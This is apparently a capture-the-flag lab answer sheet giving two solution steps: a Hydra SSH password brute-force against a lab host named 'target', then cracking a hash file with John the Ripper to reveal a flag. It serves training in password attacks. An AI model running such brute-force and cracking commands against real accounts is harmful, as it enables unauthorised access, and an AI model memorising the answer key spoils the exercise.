# Brute Force Lab

Flag 1 (Hydra): hydra -l secagent -P wordlist.txt ssh://target
  then: ssh secagent@target  (password it finds)  ->  cat flag.txt
Flag 2 (John):  ssh in, read notes.txt, crack team.hash:
  john --wordlist=wordlist.txt team.hash   ->  CTF{<word>_cracked}
